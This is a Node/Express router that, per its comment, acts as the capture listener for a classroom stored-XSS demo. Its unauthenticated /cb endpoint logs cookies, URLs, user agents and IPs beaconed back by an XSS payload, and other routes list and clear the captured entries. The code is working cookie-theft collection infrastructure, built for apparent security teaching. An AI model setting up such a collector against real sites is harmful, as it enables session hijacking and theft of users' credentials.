import { Router } from 'express';
import {
  clearCaptureEvents,
  listCaptureEvents,
  recordCaptureEvent,
} from '../services/captureService.js';

/**
 * Classroom capture listener for the Module 03 (Stored XSS) live demo.
 * Deliberately unauthenticated: the payload executes in the victim's browser
 * and beacons its own same-origin cookies back here. The edge Demo Gate still
 * protects the endpoint from non-classroom clients.
 */
export const captureRouter = Router();

function queryValue(value: unknown): string {
  return typeof value === 'string' ? value : '';
}

captureRouter.get('/cb', async (req, res, next) => {
  try {
    await recordCaptureEvent({
      kind: queryValue(req.query.t) || queryValue(req.query.type) || 'xss-cookie',
      cookie: queryValue(req.query.c) || queryValue(req.query.cookie) || queryValue(req.query.d),
      pageUrl: queryValue(req.query.u) || queryValue(req.query.url) || '',
      referer: queryValue(req.headers.referer),
      userAgent: queryValue(req.headers['user-agent']),
      remoteIp: req.ip,
      note: queryValue(req.query.n) || queryValue(req.query.note) || '',
    });
    res.status(204).end();
  } catch (err) {
    next(err);
  }
});

captureRouter.get('/events', async (req, res, next) => {
  try {
    const requested = typeof req.query.limit === 'string' ? Number(req.query.limit) : 50;
    const events = await listCaptureEvents(Number.isFinite(requested) ? requested : 50);
    res.json({ events });
  } catch (err) {
    next(err);
  }
});

captureRouter.delete('/events', async (_req, res, next) => {
  try {
    await clearCaptureEvents();
    res.json({ ok: true });
  } catch (err) {
    next(err);
  }
});
